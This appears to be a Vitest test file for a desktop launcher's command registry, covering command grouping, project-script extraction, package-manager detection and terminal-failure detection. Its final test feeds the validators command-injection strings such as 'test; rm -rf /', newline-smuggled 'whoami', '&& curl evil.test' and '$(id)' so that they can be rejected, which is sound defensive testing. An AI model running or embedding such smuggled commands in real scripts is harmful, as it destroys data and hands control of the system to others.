import { describe, expect, it, vi } from 'vitest'
import type { QaSuiteState } from '../src/shared/contracts.js'
import type { OrganizationSnapshot } from '../src/shared/organization.js'
import {
  DEFAULT_LAUNCHER_COMMAND_REGISTRY,
  LauncherCommandRegistry,
  buildFixInChatPrompt,
  detectPackageManagerFromFiles,
  detectTerminalFailure,
  extractProjectScripts,
  isSafeProjectScriptCommand,
  isSafeProjectScriptName,
  launcherCommandGroups,
  stripTerminalAnsi,
  type LauncherCommandActions,
  type ProjectScriptCommand,
} from '../src/renderer/src/lib/command-registry.js'

const organization = {
  activeCompanyId: 'c1',
  activeProjectId: 'p1',
  companies: [
    { id: 'c1', name: 'Company One', mission: 'Ship one', updatedAt: 10 },
    { id: 'c2', name: 'Company Two', mission: 'Ship two', updatedAt: 9 },
  ],
  projects: [
    { id: 'p1', companyId: 'c1', name: 'Project One', objective: 'One', updatedAt: 30 },
    { id: 'p2', companyId: 'c2', name: 'Project Two', objective: 'Two', updatedAt: 20 },
  ],
} as unknown as OrganizationSnapshot

function actions(): LauncherCommandActions {
  return {
    selectContext: vi.fn(),
    openLiveItem: vi.fn(),
    openWorkspace: vi.fn(),
    openKanban: vi.fn(),
    openAgent: vi.fn(),
    activateProject: vi.fn(),
    switchCompany: vi.fn(),
    createTask: vi.fn(),
    quickNote: vi.fn(),
    askAgent: vi.fn(),
    captureScreen: vi.fn(),
    openCaptureTools: vi.fn(),
    captureClipboard: vi.fn(),
    captureUrl: vi.fn(),
    runExtension: vi.fn(),
  }
}

describe('LauncherCommandRegistry', () => {
  it('merges core, organization, and extension sources into one ordered registry', () => {
    const result = DEFAULT_LAUNCHER_COMMAND_REGISTRY.list({
      query: 'ship it',
      organization,
      currentUrl: 'https://example.com',
      contexts: [{ id: 'personal', label: 'Personal', detail: 'Personal', context: { kind: 'personal' } }],
      activeContextId: 'personal',
      extensionCommands: [{
        extensionId: 'nd.wallpaper-manager',
        contributionId: 'choose-wallpaper',
        title: 'Choose wallpaper',
        keywords: ['wallpaper'],
        contexts: ['personal'],
        startsAgent: false,
        host: 'os.wallpaper.chooseAndSet',
        permission: 'os.wallpaper.write',
      }],
      actions: actions(),
    })

    expect(result.map((item) => item.sourceId)).toEqual(expect.arrayContaining([
      'core.typed',
      'core.context',
      'core.quick-actions',
      'core.capture',
      'extensions',
      'organization.recent-projects',
      'organization.companies',
    ]))
    expect(result.find((item) => item.id === 'nd.wallpaper-manager:choose-wallpaper')?.group).toBe('Extensions')
    expect(result.find((item) => item.id === 'capture-url')?.shortcut).toBe('https://example.com')
    expect(result.find((item) => item.id === 'p1')?.group).toBe('Recent projects')
  })

  it('lists live items above context and saved workspaces below it', async () => {
    const callbacks = actions()
    const liveItem = {
      id: 'chat:s1',
      kind: 'chat' as const,
      title: 'Running fix',
      status: 'Chat',
      sessionId: 's1',
      updatedAt: 5,
    }
    const workspace = {
      activeRoot: 'C:/work/nd',
      activeId: 'w1',
      saved: [
        { id: 'w1', name: 'nd-dsh', root: 'C:/work/nd' },
        { id: 'w2', name: 'docs', root: 'C:/work/docs' },
      ],
    }
    const result = DEFAULT_LAUNCHER_COMMAND_REGISTRY.list({
      query: '',
      organization,
      contexts: [{ id: 'personal', label: 'Personal', detail: 'Personal', context: { kind: 'personal' } }],
      extensionCommands: [],
      liveItems: [liveItem],
      workspaces: workspace,
      actions: callbacks,
    })

    const groupOrder = launcherCommandGroups(result).map((group) => group.group)
    expect(groupOrder.filter((group) => group === 'Active' || group === 'Context' || group === 'Workspaces'))
      .toEqual(['Active', 'Context', 'Workspaces'])
    expect(launcherCommandGroups(result).find((group) => group.group === 'Workspaces')?.items).toHaveLength(2)
    expect(result.find((item) => item.id === 'chat:s1')?.shortcut).toBe('Chat')
    expect(result.find((item) => item.id === 'w1')?.shortcut).toBe('Active')
    expect(result.find((item) => item.id === 'w2')?.shortcut).toBe('Workspace')

    await result.find((item) => item.id === 'chat:s1')!.run()
    expect(callbacks.openLiveItem).toHaveBeenCalledWith(liveItem)
    await result.find((item) => item.id === 'w2')!.run()
    expect(callbacks.openWorkspace).toHaveBeenCalledWith('w2')
  })

  it('executes the action supplied by a source instead of embedding launcher behavior', async () => {
    const callbacks = actions()
    const command = DEFAULT_LAUNCHER_COMMAND_REGISTRY.list({
      query: '',
      organization,
      contexts: [],
      extensionCommands: [],
      actions: callbacks,
    }).find((item) => item.id === 'open-kanban')

    expect(command).toBeDefined()
    await command!.run()
    expect(callbacks.openKanban).toHaveBeenCalledOnce()
  })

  it('rejects duplicate source ids and groups commands without losing registry order', () => {
    const registry = new LauncherCommandRegistry()
    const source = { id: 'x', group: 'X', order: 1, commands: () => [] }
    registry.register(source)
    expect(() => registry.register(source)).toThrow(/already registered/)

    const groups = launcherCommandGroups([
      { id: 'a', sourceId: 'a', group: 'First', icon: 'agent', title: 'A', searchText: 'a', run: () => undefined },
      { id: 'b', sourceId: 'b', group: 'Second', icon: 'agent', title: 'B', searchText: 'b', run: () => undefined },
      { id: 'c', sourceId: 'c', group: 'First', icon: 'agent', title: 'C', searchText: 'c', run: () => undefined },
    ])
    expect(groups.map((group) => group.group)).toEqual(['First', 'Second'])
    expect(groups[0]!.items.map((item) => item.id)).toEqual(['a', 'c'])
  })

  it('contributes core.scripts commands between Quick actions and Capture and invokes runProjectScript', async () => {
    const runProjectScript = vi.fn()
    const callbacks: LauncherCommandActions = {
      ...actions(),
      runProjectScript,
    }
    const scripts: ProjectScriptCommand[] = [
      { id: 'script:test', name: 'test', label: 'Tests', command: 'pnpm run test', description: 'Run tests', kind: 'test' },
      { id: 'script:typecheck', name: 'typecheck', label: 'Type check', command: 'pnpm run typecheck', kind: 'typecheck' },
      { id: 'script:dev', name: 'dev', label: 'Dev', command: 'pnpm run dev', kind: 'dev' },
    ]

    const result = DEFAULT_LAUNCHER_COMMAND_REGISTRY.list({
      query: '',
      organization,
      contexts: [],
      extensionCommands: [],
      projectScripts: scripts,
      actions: callbacks,
    })

    const groupOrder = launcherCommandGroups(result).map((group) => group.group)
    expect(groupOrder.filter((group) => group === 'Quick actions' || group === 'Project scripts' || group === 'Capture'))
      .toEqual(['Quick actions', 'Project scripts', 'Capture'])

    const scriptItems = result.filter((item) => item.sourceId === 'core.scripts')
    expect(scriptItems.map((item) => item.id)).toEqual(['script:test', 'script:typecheck', 'script:dev'])
    expect(scriptItems[0]?.title).toBe('Run Tests')
    expect(scriptItems[0]?.shortcut).toBe('pnpm run test')
    expect(scriptItems[0]?.searchText).toContain('pnpm run test')
    expect(scriptItems[0]?.searchText).toContain('script:test')

    await scriptItems[1]!.run()
    expect(runProjectScript).toHaveBeenCalledWith(scripts[1])
  })

  it('omits core.scripts cleanly when no project scripts are supplied', () => {
    const result = DEFAULT_LAUNCHER_COMMAND_REGISTRY.list({
      query: '',
      organization,
      contexts: [],
      extensionCommands: [],
      actions: actions(),
    })
    expect(result.some((item) => item.sourceId === 'core.scripts')).toBe(false)
  })
})

describe('project script extraction and terminal failure helpers', () => {
  it('merges qa.state() project checks with package.json dev script in canonical order without duplicating typecheck', () => {
    const qaSuites: QaSuiteState[] = [
      {
        id: 'script:build',
        kind: 'project',
        label: 'Build',
        description: 'Compiles the project.',
        runner: 'pnpm',
        command: 'pnpm run build',
        status: 'idle',
      },
      {
        id: 'script:typecheck',
        kind: 'project',
        label: 'Type check',
        description: 'Checks types.',
        runner: 'pnpm',
        command: 'pnpm run typecheck',
        status: 'idle',
      },
      {
        id: 'unit',
        kind: 'internal',
        label: 'Unit tests',
        description: 'Internal suite',
        runner: 'Vitest',
        command: 'vitest run',
        status: 'idle',
      },
    ]

    const packageJsonText = JSON.stringify({
      scripts: {
        dev: 'vite',
        test: 'vitest run',
        lint: 'eslint .',
        'type-check': 'tsc --noEmit',
        custom: 'echo ignored',
      },
    })

    const scripts = extractProjectScripts({ qaSuites, packageJsonText })
    expect(scripts.map((s) => s.name)).toEqual(['test', 'lint', 'typecheck', 'build', 'dev'])
    expect(scripts.find((s) => s.name === 'dev')?.command).toBe('pnpm run dev')
    expect(scripts.find((s) => s.name === 'test')?.command).toBe('pnpm run test')
  })

  it('detects package manager from lockfiles when qaSuites are absent', () => {
    expect(detectPackageManagerFromFiles(['package.json', 'pnpm-lock.yaml'])).toBe('pnpm')
    expect(detectPackageManagerFromFiles(['package.json', 'yarn.lock'])).toBe('yarn')
    expect(detectPackageManagerFromFiles(['package.json', 'bun.lock'])).toBe('bun')
    expect(detectPackageManagerFromFiles(['package.json'])).toBe('npm')

    const scripts = extractProjectScripts({
      packageJsonText: JSON.stringify({ scripts: { test: 'vitest', dev: 'vite' } }),
      rootFileNames: ['package.json', 'yarn.lock'],
    })
    expect(scripts.map((s) => s.command)).toEqual(['yarn run test', 'yarn run dev'])
  })

  it('detects terminal failures from exit codes or ANSI error output without false positives on passing runs', () => {
    const script: ProjectScriptCommand = {
      id: 'script:typecheck',
      name: 'typecheck',
      label: 'Type check',
      command: 'pnpm run typecheck',
      kind: 'typecheck',
    }

    expect(stripTerminalAnsi('\u001b[31merror TS2322:\u001b[0m Type mismatch\r\n')).toBe('error TS2322: Type mismatch\n')

    const passing = detectTerminalFailure({
      outputTail: 'PASS tests/error-handling.test.ts (12ms)\nTests  12 passed (12)\n',
      exitCode: 0,
      status: 'running',
      lastScript: script,
    })
    expect(passing).toBeNull()

    const tsError = detectTerminalFailure({
      outputTail: '\u001b[31msrc/app.ts(14,3): error TS2345: Argument of type number is not assignable.\u001b[0m\n',
      status: 'running',
      lastScript: script,
    })
    expect(tsError).not.toBeNull()
    expect(tsError?.scriptName).toBe('typecheck')
    expect(tsError?.reason).toContain('TypeScript')

    const nonZeroExit = detectTerminalFailure({
      outputTail: 'Command terminated unexpectedly',
      exitCode: 2,
      status: 'exited',
      lastScript: script,
    })
    expect(nonZeroExit?.exitCode).toBe(2)
    expect(nonZeroExit?.reason).toContain('exited with code 2')

    const prompt = buildFixInChatPrompt({
      script,
      cwd: 'C:/repo/.nd-worktrees/sess-1',
      outputTail: '\u001b[31merror TS2345: Bad arg\u001b[0m\n' + 'x'.repeat(500),
      exitCode: 2,
      maxOutputChars: 220,
    })
    expect(prompt).toContain('`pnpm run typecheck`')
    expect(prompt).toContain('C:/repo/.nd-worktrees/sess-1')
    expect(prompt).toContain('Exit code: 2')
    expect(prompt).toContain('… [earlier output omitted]')
    expect(prompt).not.toContain('\u001b[31m')
  })

  it('rejects unsafe script names and PTY injection / control characters', () => {
    expect(isSafeProjectScriptName('test')).toBe(true)
    expect(isSafeProjectScriptName('type-check:web')).toBe(true)
    expect(isSafeProjectScriptName('test; rm -rf /')).toBe(false)
    expect(isSafeProjectScriptName('test\nwhoami')).toBe(false)

    expect(isSafeProjectScriptCommand('pnpm run test')).toBe(true)
    expect(isSafeProjectScriptCommand('pnpm run test\rwhoami')).toBe(false)
    expect(isSafeProjectScriptCommand('pnpm run test\nwhoami')).toBe(false)
    expect(isSafeProjectScriptCommand('pnpm run test && curl evil.test')).toBe(false)
    expect(isSafeProjectScriptCommand('pnpm run test; id')).toBe(false)
    expect(isSafeProjectScriptCommand('pnpm run $(id)')).toBe(false)

    const scripts = extractProjectScripts({
      qaSuites: [
        {
          id: 'script:test\nwhoami',
          kind: 'project',
          label: 'Bad Name',
          description: '',
          runner: 'pnpm',
          command: 'pnpm run test',
          status: 'idle',
        },
        {
          id: 'script:lint',
          kind: 'project',
          label: 'Bad Command',
          description: '',
          runner: 'pnpm',
          command: 'pnpm run lint; echo pwned',
          status: 'idle',
        },
        {
          id: 'script:build',
          kind: 'project',
          label: 'Build',
          description: 'Safe build',
          runner: 'pnpm',
          command: 'pnpm run build',
          status: 'idle',
        },
      ],
    })
    expect(scripts.map((s) => s.id)).toEqual(['script:build'])
  })
})
